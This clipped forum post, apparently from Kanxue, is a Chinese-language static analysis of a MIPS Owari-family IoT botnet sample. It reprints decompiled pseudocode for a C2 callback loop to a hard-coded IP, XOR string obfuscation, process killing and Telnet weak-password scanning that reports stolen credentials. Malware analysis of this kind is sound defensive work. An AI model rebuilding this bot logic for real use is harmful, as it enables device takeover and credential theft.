---
title: 【看雪】记一次对MIPS架构下某C2程序分析
source: https://bbs.kanxue.com/thread-293739.htm
source_host: bbs.kanxue.com
clip_date: 2026-12-02T01:53:05+08:00
trace_id: 33750ebb-9e05-47dd-bbb9-cc720507bd00
content_hash: c332f9fa67de26d25c000d2c112ca5916cdc64fd9e3b507da1dd029266a55a0e
status: synced
tags:
  - 看雪
  - 恶意样本
  - MIPS逆向
series: null
feed_source: 看雪·逆向工程
ai_summary: MIPS 架构的 Linux IoT 僵尸网络样本静态分析：一个受 C2 控制的 Bot，兼具 Telnet 弱口令扫描、弱口令上报与多种 Flood 攻击能力。
ai_summary_style: key-points:weak
images_status:
  total: 15
  succeeded: 15
  failed_urls: []
notion_page_id: 42975244-d011-81fa-9328-d115e84f8aaa
ioc:
  cves: []
  cwes: []
  hashes:
    - 900f628cdbf9a814a8cdfb059b788b03952f3de51ed79eec0faada6ff991901b
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points:weak）**
>
> MIPS 架构的 Linux IoT 僵尸网络样本静态分析：一个受 C2 控制的 Bot，兼具 Telnet 弱口令扫描、弱口令上报与多种 Flood 攻击能力。
> 
> - **架构差异：** 该样本为 Linux MIPS o32 ABI；系统调用号以 4000 为基数，通过 `$v0` 传入，参数使用 `$a0`–`$a3`，`syscall` 进入内核，`$v0` 返回结果，`$a3` 表示是否出错。
> - **字符串混淆：** 自实现的字符串注册、解密和取值三件套；密钥 `dword_4627BC=0xDEDEFBAF` 按字节四次异或得 `0x54`，即对该家族使用 XOR 0x54 解密，也被用于混淆用户名和密码。
> - **外联与守护：** `sub_4112EC` 硬编码 C2 IP `104.105.18.197`；用 Xorshift128 生成随机数和随机字母；`fork` + `setsid` + 关闭 0/1/2 后化守护进程，`prctl` 改进程名，并用 `select` 循环收发。
> - **主控协议：** 每条命令以 4 字节标识、1 字节功能号、1 字节数量、若干 (IP, 端口, 权重) 元组和字符串参数组成；`sub_400950` 注册 20 个攻击函数，按功能号分派并 `fork` 执行。
> - **扫描与上报：** 随机拼接 IPv4 并探测 23 端口，构造 TCP SYN 包过滤 SYN-ACK 后建立连接；用带权重凭据表尝试 Telnet 登录，以 `OWARI: applet not found` 特征判定可执行命令，成功则回连上报目标 IP、端口及账号密码。
> - **攻击能力：** 含 UDP 变长洪泛、`udpbypass_flood` 等分支；`sub_40A65C` 通过 `readlink` 遍历并 `kill` 指定进程（作者发现部分字符串表项解密异常，疑似反编译或样本自身问题）。

打算研究研究病毒分析，于是在网上随便找了一个样本就开始分析，拿到之后发现这是MIPS架构的程序，此前主要接触的是 x86 和 ARM 架构下的二进制程序，也没办法模拟MIPS的环境，问了问ai，觉得分析起来问题不大，就靠着ai把这个程序静态分析了一遍，在这里记录一一下分析过程

在分析之前特地查询了MIPS 架构与常见 x86 架构之间的差异。Linux MIPS o32 ABI 的系统调用编号以 4000 为基数，通过 `$v0` 寄存器传递系统调用编号，使用 `$a0` 至 `$a3` 传递前四个参数，并通过 `syscall` 指令进入内核。系统调用完成后，通过 `$v0` 获取返回值，通过 `$a3` 判断是否发生错误。所以在程序中经常能看到下面的程序

![Snipaste\_2026-11-30\_19-43-03](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0606dc763a3e1e9d.png)

需要我们查一下对应的函数，在之后的分析中已经这些函数重命名为对应的系统函数，下面开始分析

## 分析过程

进入程序之后定位到主函数 `sub_41159C` ，把之前识别出来的系统调用函数重命名之后，整个程序的逻辑还是比较清晰的。

大致看了一遍，发现前半部分主要是在进行初始化以及调用一些子函数，后半部分则是建立 Socket 连接，并在一个循环中不断接收和处理数据。看到这里初步怀疑这是一个受 C2 服务器控制的程序，不过具体功能还需要进一步分析。

先从前面的几个初始化函数入手，看看程序在建立连接之前都做了哪些操作

```python
int __fastcall sub_41159C(int n2, _DWORD *a2)
{
  int self_ip; // $v0
  int v5; // $a3
  int v6; // $a2
  int v7; // $a1
  int v8; // $a0
  int n15; // $s0
  int n31; // $s0
  _BYTE *n9_4; // $a0
  int n15_1; // $s0
  int n31_1; // $s0
  int v14; // $a3
  int v15; // $a2
  int v16; // $v0
  int v17; // $a3
  int v18; // $a3
  int v19; // $a3
  int v20; // $a2
  int v21; // $a1
  int v22; // $a0
  int v23; // $a3
  int v24; // $a2
  int v25; // $a1
  int v26; // $a0
  int v27; // $a3
  int v28; // $a2
  int v29; // $a1
  int v30; // $a0
  int v31; // $a3
  int v32; // $a2
  int v33; // $a1
  int v34; // $a0
  int v35; // $a3
  int v36; // $a2
  int v37; // $a1
  int v38; // $a0
  bool v39; // dc
  int v40; // $a3
  int v41; // $a2
  int v42; // $a1
  int v43; // $a0
  int result; // $v0
  _BYTE *n9_2; // $s0
  int n32; // $v0
  int v47; // $s7
  int v48; // $a3
  int v49; // $a2
  int v50; // $a1
  int v51; // $a3
  int v52; // $a2
  int v53; // $a1
  int v54; // $a3
  int v55; // $a2
  int v56; // $a1
  int v57; // $a3
  char *v58; // $v0
  _BYTE *v59; // $v0
  int v60; // $a1
  int v61; // $a0
  int v62; // $a2
  int n5_1; // $a1
  int v64; // $v1
  _DWORD *v65; // $v0
  int v66; // $a2
  _WORD *n5_2; // $a1
  int v68; // $v0
  _DWORD *v69; // $s0
  int v70; // $a2
  int v71; // $v0
  int v72; // $a3
  int v73; // $v0
  int v74; // $s1
  int v75; // $v0
  int v76; // $a3
  int v77; // $a3
  int v78; // $a3
  int v79; // $a2
  int v80; // $a1
  unsigned int v81; // $v0
  _WORD n5[2]; // [sp+20h] [-570h] BYREF
  int n4; // [sp+24h] [-56Ch] BYREF
  int v84; // [sp+28h] [-568h] BYREF
  int v85; // [sp+2Ch] [-564h] BYREF
  _DWORD v86[2]; // [sp+30h] [-560h] BYREF
  char n9_3[32]; // [sp+38h] [-558h] BYREF
  _BYTE n9[32]; // [sp+58h] [-538h] BYREF
  char v89; // [sp+78h] [-518h] BYREF
  _BYTE v90[128]; // [sp+F8h] [-498h] BYREF
  _BYTE v91[1024]; // [sp+178h] [-418h] BYREF
  _BYTE *n9_1; // [sp+578h] [-18h]
  char *v93; // [sp+57Ch] [-14h]
  int *p_n4; // [sp+580h] [-10h]
  int *v95; // [sp+584h] [-Ch]
  _DWORD *v96; // [sp+588h] [-8h]

  v85 = 0;
  self_ip = sub_41240C();
  n23 = 23;
  self_ip = self_ip;
  ::n2 = 2;
  dword_46697C = -1334109607;
  sub_40C040();
  psub_4112EC = (int (*)())sub_4112EC;
  sub_40CD8C(v8, v7, v6, v5);
  n9_1 = n9;
  sub_412034(n9, 32);
  if ( n2 == 2 && strlen2((_BYTE *)a2[1]) < 32 )
  {
    sub_411FA4(n9_1, (_BYTE *)a2[1]);
    n9_2 = (_BYTE *)a2[1];
    n32 = strlen2(n9_2);
    sub_412034(n9_2, n32);
  }
  n15 = strlen2((_BYTE *)*a2);
  if ( n15 >= 16 )
    n15 = 15;
  n31 = xor_shift_rand() % (20 - n15) + n15;
  if ( n31 >= 32 )
    n31 = 31;
  Xorshift_rand(n9_3, n31);
  n9_4 = (_BYTE *)*a2;
  n9_3[n31] = 0;
  sub_411FA4(n9_4, n9_3);
  sub_412034(n9_3, 32);
  n15_1 = strlen2((_BYTE *)*a2);
  if ( n15_1 >= 16 )
    n15_1 = 15;
  n31_1 = xor_shift_rand() % (20 - n15_1) + n15_1;
  if ( n31_1 >= 32 )
    n31_1 = 31;
  Xorshift_rand(n9_3, n31_1);
  n9_3[n31_1] = 0;
  prctl1(15, (int)n9_3, v15, v14);
  xor_unk_466420(4u);
  v16 = return_unk_466420(4, &v85);
  write1(1, v16, v85, v17);
  write1(1, (int)"\n", 1, v18);
  xor_unk_466420_1(4u);
  sub_400950();
  sub_40A65C(v22, v21, v20, v19);              
  sub_40DBB4(v26, v25, v24, v23);               
  sub_40BDC4(v30, v29, v28, v27);
  feed_dog(v34, v33, v32, v31);
  v39 = fork(v38, v37, v36, v35) <= 0;
  result = 0;
  if ( v39 )
  {
    v47 = 0;
    setsid(v43, v42, v41, v40);
    close__(0, v50, v49, v48);
    close__(1, v53, v52, v51);
    close__(2, v56, v55, v54);
    v93 = &v89;
    v96 = v86;
    v95 = &v84;
    p_n4 = &n4;
    while ( 1 )
    {
      do
      {
        while ( 1 )
        {
          do
          {
            v58 = v93;
            do
            {
              *(_DWORD *)v58 = 0;
              v58 += 4;
            }
            while ( v58 != v90 );
            v59 = v90;
            do
            {
              *(_DWORD *)v59 = 0;
              v59 += 4;
            }
            while ( v59 != v91 );
            if ( dword_4627C0 != -1 )
              *(_DWORD *)&n5[2 * ((unsigned int)dword_4627C0 >> 5) + 44] |= 1 << dword_4627C0;
            if ( socket1 == -1 )
            {
              // ;0x2 -> AF_INET
              // 0x2 -> SOCK_DGRAM
              v73 = socket(2, 2, 0, v57);
              v74 = v73;
              socket1 = v73;
              if ( v73 != -1 )
              {
                v75 = fcntl(v73, 3, 0, v72);
                fcntl(v74, 4, v75 | 0x80, v76);
                if ( psub_4112EC )
                  psub_4112EC();
                byte_464328 = 1;
                connect(socket1, (int)&::n2, 16, v77);
              }
            }
            v60 = socket1;
            if ( byte_464328 )
              *(_DWORD *)&n5[2 * (socket1 >> 5) + 108] |= 1 << socket1;
            else
              *(_DWORD *)&n5[2 * (socket1 >> 5) + 44] |= 1 << socket1;
            v61 = dword_4627C0;
            if ( dword_4627C0 < v60 )
              v61 = v60;
            v86[0] = 10;
            v86[1] = 0;
            v64 = newselect(v61 + 1, (int)v93, (int)v90, 0);
          }
          while ( v64 == -1 );
          if ( !v64 )
          {
            n5[0] = 0;
            v39 = v47 % 6 == 0;
            ++v47;
            if ( v39 )
              send(socket1, (int)n5, 2, 0x4000);
          }
          if ( !byte_464328 )
            break;
          byte_464328 = 0;
          if ( ((*(_DWORD *)&n5[2 * (socket1 >> 5) + 108] >> socket1) & 1) == 0 )
          {
            if ( socket1 != -1 )
              close__(socket1, n5_1, v62, v57);
            goto LABEL_34;
          }
          n4 = 4;
          v84 = 0;
          getsockopt(socket1, 0xFFFF, 4103, (int)v95, p_n4);
          if ( v84 )
          {
            close__(socket1, v80, v79, v78);
            socket1 = -1;
            v81 = xor_shift_rand();
            sub_41A6E0(v81 % 0xA + 1);
          }
          else
          {
            HIBYTE(n5[0]) = strlen2(n9_1);
            self_ip = sub_41240C();
            send(socket1, (int)&unk_420E60, 4, 0x4000);
            send(socket1, (int)n5, 1, 0x4000);
            if ( HIBYTE(n5[0]) )
              send(socket1, (int)n9_1, HIBYTE(n5[0]), 0x4000);
          }
        }
      }
      while ( socket1 == -1 || ((*(_DWORD *)&n5[2 * (socket1 >> 5) + 44] >> socket1) & 1) == 0 );
      n5[0] = 0;
      v65 = sub_416830();
      *v65 = 0;
      v69 = v65;
      // ;0x4002 -> MSG_PEEK | 0x4000
      v68 = recv(socket1, (int)n5, 2, 16386);
      if ( v68 == -1 )
        goto LABEL_55;
      if ( !v68 )
        goto LABEL_44;
      v70 = n5[0];
      if ( n5[0] )
      {
        if ( n5[0] >= 0x401u )
        {
          close__(socket1, (int)v91, n5[0], v57);
          socket1 = -1;
        }
        else
        {
          *v69 = 0;
          // ;0x4002 -> MSG_PEEK | 0x4000
          v71 = recv(socket1, (int)v91, v70, 16386);
          if ( v71 == -1 )
          {
LABEL_55:
            if ( *v69 != 11 && *v69 != 4 )
            {
LABEL_44:
              if ( socket1 != -1 )
                close__(socket1, (int)n5_2, v66, v57);
LABEL_34:
              socket1 = -1;
              sub_41A6E0(1);
            }
          }
          else
          {
            n5_2 = n5;
            if ( !v71 )
              goto LABEL_44;
            recv(socket1, (int)n5, 2, 0x4000);
            recv(socket1, (int)v91, n5[0], 0x4000);
            if ( n5[0] )
              sub_4004C0((int)v91, n5[0]);
          }
        }
      }
      else
      {
        recv(socket1, (int)n5, 2, 0x4000);
      }
    }
  }
  return result;
}
```

接下来直接开始分析

直接点开第一个函数进行分析，发现sub_4112EC直接暴露了外联ip

```python
unsigned int sub_4112EC()
{
  unsigned __int8 *v0; // $v0
  unsigned __int8 *v1; // $s1
  int v2; // $s0
  unsigned int v3; // $hi

  v0 = sub_40D268("104.105.18.197");
  v1 = v0;
  if ( v0 )
  {
    v2 = *((_DWORD *)v0 + 1);
    v3 = xor_shift_rand() % *v0;
    if ( !*v1 )
      _break(7u, 0);
    dword_46697C = *(_DWORD *)(4 * v3 + v2);
    sub_40D1FC((int)v1);
  }
  else
  {
    dword_46697C = init_addr("104.105.18.197");
  }
  xor_unk_466420(2u);
  n23 = *(_WORD *)return_unk_466420(2, 0);
  return xor_unk_466420_1(2u);
}
```

## sub_40C040

sub_40C040中有大量对字符串的操作，是这个程序的字符串注册函数，使用sub——40BF7C把加密字符串地址存储到unk_466420内，这和sub_40BE98，sub_40BE64共同组成了这个程序的字符串操作部分

![Snipaste\_2026-11-30\_22-13-54](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/97a2cc12d722ac6e.png)

sub_40BE98是字符串的解密函数，对数据进行了多次异或操作，dword_4627BC的值为0xDEDEFBAF，将其拆分为四个字节后进行异或运算：0xDE ^ 0xDE ^ 0xFB ^ 0xAF = 0x54，可以确定这个程序是进行XOR 0x54解密，同时这也是这个恶意代码家族的特征，但是特征不明显，在后续比对中发现

```python
unsigned int __fastcall xor_unk_466420(unsigned __int8 a1)
{
  char *v1; // $a2
  unsigned int result; // $v0
  char v3; // $t2
  char v4; // $t1
  int v5; // $t0
  char v6; // $a3
  int v7; // $a1
  _BYTE *v8; // $a0

  v1 = (char *)&unk_466420 + 8 * a1;
  result = (unsigned int)dword_4627BC >> 8;
  if ( *((_WORD *)v1 + 2) )
  {
    v3 = BYTE2(dword_4627BC);
    v4 = BYTE1(dword_4627BC);
    v5 = dword_4627BC >> 24;
    v6 = dword_4627BC;
    v7 = 0;
    do
    {
      *(_BYTE *)(v7 + *(_DWORD *)v1) ^= v6;
      *(_BYTE *)(v7 + *(_DWORD *)v1) ^= v3;
      *(_BYTE *)(v7 + *(_DWORD *)v1) ^= v4;
      v8 = (_BYTE *)(v7 + *(_DWORD *)v1);
      ++v7;
      *v8 ^= v5;
      result = v7 < *((unsigned __int16 *)v1 + 2);
    }
    while ( v7 < *((unsigned __int16 *)v1 + 2) );
  }
  return result;
}
```

sub_40BE64负责从unk_466420中取值

```python
int __fastcall return_unk_466420(int a1, _DWORD *a2)
{
  unsigned __int16 *v2; // $a0

  v2 = (unsigned __int16 *)((char *)&unk_466420 + 8 * a1);
  if ( a2 )
    *a2 = v2[2];
  return *(_DWORD *)v2;
}
```

## sub_40CD30&sub_40CEB0

这个程序使用Xorshift128 算法生成随机数和随机字母，分别更名为xor_shift_rand，Xorshift_rand

![Snipaste\_2026-11-30\_19-54-43](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/9849b114537d31f8.png)

![Snipaste\_2026-11-30\_19-56-24](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/65f26893339c9447.png)

## sub_40A65C

这个函数内部多次调用了sub_40A3A8函数，经过分析判断这个部分是用来杀死指定进程

```python
int sub_40A3A8()
{
  int v0; // $v0
  int v1; // $a3
  int v2; // $a2
  int v3; // $s2
  int result; // $v0
  int v5; // $a3
  int v6; // $a2
  int v7; // $a1
  int v8; // $v0
  int v9; // $s0
  int types_end; // $s0
  int pid; // $s0
  int v12; // $a3
  int v13; // $a2
  int v14; // $a1
  int _104.105.18.197; // $a0
  int v16; // $a3
  int v17; // $a2
  int v18; // $a1
  int v19; // $a0
  int v20; // $a3
  int v21; // $a2
  int v22; // [sp+18h] [-108h] BYREF
  int v23[65]; // [sp+1Ch] [-104h] BYREF

  xor_unk_466420(0x90u);
  v0 = return_unk_466420(144, &v22);
  v3 = open1(v0, 0, v2, v1);
  xor_unk_466420_1(0x90u);
  result = -1;
  if ( v3 != -1 )
  {
    while ( 1 )
    {
      sub_418420(v23, 0, 256);
      if ( !sub_41234C(v3, v23, 256) )
        break;
      xor_unk_466420(0xEu);
      v9 = return_unk_466420(14, &v22);
      v8 = sub_418880(v23);
      types_end = find_types_end((int)v23, v8, v9, v22);
      xor_unk_466420_1(0xEu);
      if ( types_end > 0 )
      {
        pid = sub_41A360((char *)v23 + types_end);
        if ( pid )
        {
          if ( pid != getpid(_104.105.18.197, v14, v13, v12) && pid != getppid(v19, v18, v17, v16) )
            kill(pid, 9, v21, v20);
        }
      }
    }
    return close__(v3, v7, v6, v5);
  }
  return result;
}
```

但是在分析这个函数过程中发现字符串表的第0x91项解密出来时不可打印字符，交叉引用也没有发现其他调用，后面询问ai也没找到其他调用，这个参数传到readlink内之后会导致参数不合法运行失败，而后续代码不会执行

![Snipaste\_2026-11-30\_20-53-45](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/683b47e74a3f7b49.png)

怀疑可能是反编译存在问题，便忽略这个问题继续往下分析，sub_40CC88是在执行opendir函数，而0xE项字符串解密出来也是不可打印字符，运行之后也会导致程序无法向下执行，由于目前只进行了静态分析，暂时无法确定是字符串解密过程存在遗漏，还是该样本本身存在问题。不过从后面的 `getpid` 、 `getppid` 和 `kill` 等函数调用来看，基本可以判断这部分代码具有终止指定进程的功能，因此暂时跳过这个问题，继续向下分析。

![image-20261130205848351](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/9897ae42efc23bfe.png)

```python
int __fastcall sub_40CC88(_BYTE *n9)
{
  int v2; // $v0
  int v3; // $s0
  int v5; // $a1

  if ( dword_4642D8 )
  {
    v2 = ((int (__fastcall *)(_BYTE *, const char *))dword_4642D8)(n9, "opendir");
  }
  else
  {
    dword_4642D8 = sub_4133F0((int *)0xFFFFFFFF, "opendir");
    v2 = ((int (__fastcall *)(_BYTE *, int))dword_4642D8)(n9, v5);
  }
  v3 = v2;
  if ( v2 )
  {
    dword_4641D4 = v2;
    sub_411FA4(::n9, n9);
  }
  return v3;
}
```

## sub_40DBB4

这段代码中使用sub_40D9B0注册了大量用户名和密码

![Snipaste\_2026-11-30\_21-04-04](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c414f0eb03acbc85.png)

sub_40D9B0把用户名、密码和权重存放到起始dword_464318的结构体中，其中偏移+0：用户名指针、+4：密码指针、+8权重占比起始值、+10权重占比末尾值、+12：用户名长度、+13：密码长度。这个函数除了存储用户名和密码之外，还记录了每组凭据对应的权重，后续程序会根据随机数和权重选择所使用的凭据，而不是简单地按照注册顺序进行尝试。

```python
_DWORD *__fastcall sub_40D9B0(_BYTE *a1, _BYTE *a2, __int16 a3)
{
  _DWORD *result; // $v0
  _DWORD *v6; // $s3
  int v7; // $s6
  int v8; // $v0
  int i; // $s0
  int v10; // $s2
  _DWORD *v11; // $s1
  _BYTE *v12; // $v1
  int v13; // $s3
  int v14; // $s6
  int v15; // $v0
  int i_1; // $s0
  int v17; // $s1
  _DWORD *v18; // $s2
  _BYTE *v19; // $v1
  __int16 v20; // $a3
  int v21; // $v1
  __int16 v22; // $a2
  int v23; // $a0

  result = sub_4195E0((_DWORD *)dword_464318, 16 * dword_4642EC + 16);
  v6 = result;
  if ( result )
  {
    dword_464318 = (int)result;
    v7 = dword_4642EC;
    v8 = strlen2(a1);
    i = v8 + 1;
    v10 = v8;
    v11 = malloc(v8 + 1);
    strcpy((int)v11, (int)a1, i);
    v12 = v11;
    if ( v10 > 0 )
    {
      do
        *v12++ ^= 0x54u;
      while ( v12 != (char *)v11 + v10 );
    }
    *(_BYTE *)(16 * dword_4642EC + dword_464318 + 12) = v10;
    v6[4 * v7] = v11;
    v13 = dword_4642EC;
    v14 = dword_464318;
    v15 = strlen2(a2);
    i_1 = v15 + 1;
    v17 = v15;
    v18 = malloc(v15 + 1);
    strcpy((int)v18, (int)a2, i_1);
    v19 = v18;
    if ( v17 > 0 )
    {
      do
        *v19++ ^= 0x54u;
      while ( v19 != (char *)v18 + v17 );
    }
    *(_BYTE *)(16 * dword_4642EC + dword_464318 + 13) = v17;
    v20 = word_46431C;
    v21 = 16 * dword_4642EC + dword_464318;
    v22 = a3 + word_46431C;
    result = (_DWORD *)(16 * v13 + v14);
    v23 = dword_4642EC + 1;
    *(_WORD *)(v21 + 10) = a3 + word_46431C;
    *(_WORD *)(v21 + 8) = v20;
    result[1] = v18;
    dword_4642EC = v23;
    word_46431C = v22;
  }
  return result;
}
```

之后生成随机数，并把这个随机数拼接成ipv4地址，并进行丢弃或保留后续处理

![Snipaste\_2026-11-30\_21-12-56](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2079804a688a9a8d.png)

先看分析192开头的部分，根据第二段的情况进行跳转，为什么要判断这些数也没搞懂，直接到跳转的地方看他在干什么

![Snipaste\_2026-11-30\_21-16-21](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/61606c37cc50bccf.png)

到LABEL_125之后发现简单操作之后就直接就拼接成ipv4地址之后把这个ip作为目的ip构建tcp-SYN数据包，ip判断部分其实还是没看懂，但是不影响继续往下分析，从435行到1804行都是在判断ip地址，便不再详细分析

![Snipaste\_2026-11-30\_21-17-52](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c84b2e7aae6b7996.png)

继续向下可以看到 `recvfrom` 函数，程序在接收到返回的数据包之后，会对其中的 IP 地址、端口以及 TCP 标志位等信息进行检查。如果是目标的 SYN-ACK 响应包则使用sub_40D894函数建立tcp连接。结合这里使用的23端口以及前面注册的大量用户名和密码，基本可以确定这部分代码是在进行 Telnet 扫描。

![Snipaste\_2026-11-30\_21-23-51](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/daf907d2cb7fd15a.png)

在这端程序中频繁使用了一个结构体，结合初始化过程和后续代码对这块内容的使用，可以判断出这是储存连接信息的结构体

其中的字段如下：

![Snipaste\_2026-11-30\_22-04-43](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/075bc75223fb0697.png)

这部分代码比较长，但是把前面的结构体字段搞清楚之后，再来看这段代码就容易理解很多了。

程序会根据当前连接所处的状态，对接收到的数据进行判断，并执行对应的操作。

![Snipaste\_2026-11-30\_22-07-08](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/86eb18d0841c5737.png)

整个状态机主要负责以下几个阶段：

处理 Telnet 协议相关数据。

识别登录提示并进行凭据尝试。

检查目标设备是否能够执行 Shell 命令。

根据目标返回的数据判断交互结果。

对符合条件的结果进行远程上报。

在分析最后几个状态时，发现了与 BusyBox 相关的 `OWARI` 字符串，以及 `OWARI: applet not found` 这一返回内容。

刚开始看到这个返回内容的时候还比较奇怪，为什么程序要专门去判断一条命令执行失败的信息。后来发现这里并不是要求命令本身执行成功，而是试图通过目标返回的特定内容，判断是否已经具备执行命令的能力。

同时也根据这个特征判断出这个程序是Owari 家族特征的 Linux IoT 僵尸网络 Bot

继续分析最后一个状态，发现程序在匹配到特定的返回内容之后，会通过 `fork` 创建子进程，并尝试建立新的网络连接。

这里再次出现了之前分析主函数时发现的硬编码外联 IP。

![Snipaste\_2026-11-30\_22-10-16](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2bd449211fd3f4a3.png)

通过观察后续的 `send` 函数，可以发现程序尝试将目标 IP、端口以及对应的用户名和密码等信息发送出去。

因此可以判断，这个模块并不只是简单地扫描开放的 Telnet 端口，还会尝试进行弱口令登录，并将符合条件的结果上报给远程服务器。

## C2主程序

这里程序逻辑就非常明显了，回连攻击主机，并接收数据，之后调用sub_4004C0函数

```python
  if ( v39 )
  {
    v47 = 0;
    setsid(v43, v42, v41, v40);
    close__(0, v50, v49, v48);
    close__(1, v53, v52, v51);
    close__(2, v56, v55, v54);
    v93 = &v89;
    v96 = v86;
    v95 = &v84;
    p_n4 = &n4;
    while ( 1 )
    {
      do
      {
        while ( 1 )
        {
          do
          {
            v58 = v93;
            do
            {
              *(_DWORD *)v58 = 0;
              v58 += 4;
            }
            while ( v58 != v90 );
            v59 = v90;
            do
            {
              *(_DWORD *)v59 = 0;
              v59 += 4;
            }
            while ( v59 != v91 );
            if ( dword_4627C0 != -1 )
              *(_DWORD *)&n5[2 * ((unsigned int)dword_4627C0 >> 5) + 44] |= 1 << dword_4627C0;
            if ( socket1 == -1 )
            {
              // ;0x2 -> AF_INET
              // 0x2 -> SOCK_DGRAM
              v73 = socket(2, 2, 0, v57);
              v74 = v73;
              socket1 = v73;
              if ( v73 != -1 )
              {
                v75 = fcntl(v73, 3, 0, v72);
                fcntl(v74, 4, v75 | 0x80, v76);
                if ( psub_4112EC )
                  psub_4112EC();
                byte_464328 = 1;
                connect(socket1, (int)&::n2, 16, v77);
              }
            }
            v60 = socket1;
            if ( byte_464328 )
              *(_DWORD *)&n5[2 * (socket1 >> 5) + 108] |= 1 << socket1;
            else
              *(_DWORD *)&n5[2 * (socket1 >> 5) + 44] |= 1 << socket1;
            v61 = dword_4627C0;
            if ( dword_4627C0 < v60 )
              v61 = v60;
            v86[0] = 10;
            v86[1] = 0;
            v64 = newselect(v61 + 1, (int)v93, (int)v90, 0);
          }
          while ( v64 == -1 );
          if ( !v64 )
          {
            n5[0] = 0;
            v39 = v47 % 6 == 0;
            ++v47;
            if ( v39 )
              send(socket1, (int)n5, 2, 0x4000);
          }
          if ( !byte_464328 )
            break;
          byte_464328 = 0;
          if ( ((*(_DWORD *)&n5[2 * (socket1 >> 5) + 108] >> socket1) & 1) == 0 )
          {
            if ( socket1 != -1 )
              close__(socket1, n5_1, v62, v57);
            goto LABEL_34;
          }
          n4 = 4;
          v84 = 0;
          getsockopt(socket1, 0xFFFF, 4103, (int)v95, p_n4);
          if ( v84 )
          {
            close__(socket1, v80, v79, v78);
            socket1 = -1;
            v81 = xor_shift_rand();
            sub_41A6E0(v81 % 0xA + 1);
          }
          else
          {
            HIBYTE(n5[0]) = strlen2(n9_1);
            self_ip = sub_41240C();
            send(socket1, (int)&unk_420E60, 4, 0x4000);
            send(socket1, (int)n5, 1, 0x4000);
            if ( HIBYTE(n5[0]) )
              send(socket1, (int)n9_1, HIBYTE(n5[0]), 0x4000);
          }
        }
      }
      while ( socket1 == -1 || ((*(_DWORD *)&n5[2 * (socket1 >> 5) + 44] >> socket1) & 1) == 0 );
      n5[0] = 0;
      v65 = sub_416830();
      *v65 = 0;
      v69 = v65;
      // ;0x4002 -> MSG_PEEK | 0x4000
      v68 = recv(socket1, (int)n5, 2, 16386);
      if ( v68 == -1 )
        goto LABEL_55;
      if ( !v68 )
        goto LABEL_44;
      v70 = n5[0];
      if ( n5[0] )
      {
        if ( n5[0] >= 0x401u )
        {
          close__(socket1, (int)v91, n5[0], v57);
          socket1 = -1;
        }
        else
        {
          *v69 = 0;
          // ;0x4002 -> MSG_PEEK | 0x4000
          v71 = recv(socket1, (int)v91, v70, 16386);
          if ( v71 == -1 )
          {
LABEL_55:
            if ( *v69 != 11 && *v69 != 4 )
            {
LABEL_44:
              if ( socket1 != -1 )
                close__(socket1, (int)n5_2, v66, v57);
LABEL_34:
              socket1 = -1;
              sub_41A6E0(1);
            }
          }
          else
          {
            n5_2 = n5;
            if ( !v71 )
              goto LABEL_44;
            recv(socket1, (int)n5, 2, 0x4000);
            recv(socket1, (int)v91, n5[0], 0x4000);
            if ( n5[0] )
              sub_4004C0((int)v91, n5[0]);
          }
        }
      }
      else
      {
        recv(socket1, (int)n5, 2, 0x4000);
      }
    }
  }
  return result;
```

sub_4004C0建立了一个结构体，存储连接信息和指令，并传入sub_300324中

```python
void __fastcall sub_4004C0(int a1, unsigned int n5)
{
  int v4; // $s7
  int v5; // $s6
  unsigned int n2; // $s5
  int v7; // $v0
  int v8; // $s0
  unsigned __int8 *v9; // $s3
  int v10; // $s1
  unsigned __int8 v11; // $v0
  int v12; // $v1
  int i; // $fp
  int v14; // $a0
  int i_1; // $s0
  int i_3; // $s4
  int v17; // $s1
  int v18; // $s2
  int v19; // $s5
  int i_2; // $s3
  int v21; // $a0
  _BYTE *v22; // $v1
  int v23; // $a0
  int *v24; // $s0
  int j; // $s1
  int v26; // $v0
  _DWORD *v27; // $v0
  unsigned __int8 v28; // $v1
  int v29; // [sp+20h] [-18h] BYREF
  int v30; // [sp+24h] [-14h] BYREF
  int v31; // [sp+28h] [-10h]
  int v32; // [sp+2Ch] [-Ch]
  int v33; // [sp+30h] [-8h]

  if ( n5 >= 4 )
  {
    strcpy((int)&v29, a1, 4);
    v4 = v29;
    if ( n5 != 4 )
    {
      v32 = *(char *)(a1 + 4);
      if ( n5 != 5 )
      {
        v5 = *(unsigned __int8 *)(a1 + 5);
        if ( *(_BYTE *)(a1 + 5) )
        {
          n2 = n5 - 6;
          if ( n5 - 6 >= 5 * v5 )
          {
            v7 = calloc(*(unsigned __int8 *)(a1 + 5), 24);
            v8 = v7;
            if ( v7 )
            {
              v9 = (unsigned __int8 *)(a1 + 6);
              v31 = v7;
              if ( v5 > 0 )
              {
                v10 = a1 + 5 * v5 + 6;
                do
                {
                  strcpy((int)&v30, (int)v9, 4);
                  v11 = v9[4];
                  v12 = v30;
                  v9 += 5;
                  *(_BYTE *)(v8 + 20) = v11;
                  *(_DWORD *)(v8 + 4) = v12;
                  *(_DWORD *)(v8 + 16) = v12;
                  *(_WORD *)v8 = 2;
                  v8 += 24;
                }
                while ( v9 != (unsigned __int8 *)v10 );
                n2 = n5 - 5 * v5 - 6;
              }
              if ( !n2 )
                goto LABEL_14;
              i = *v9;
              if ( !*v9 )
              {
                *(_DWORD *)sub_416830() = 0;
                sub_400324(v4, v32 & 0xFF, v5, v31, i, 0);
                sub_419450(v31);
                return;
              }
              v33 = calloc(*v9, 8);
              if ( !v33 )
              {
LABEL_14:
                sub_419450(v31);
                return;
              }
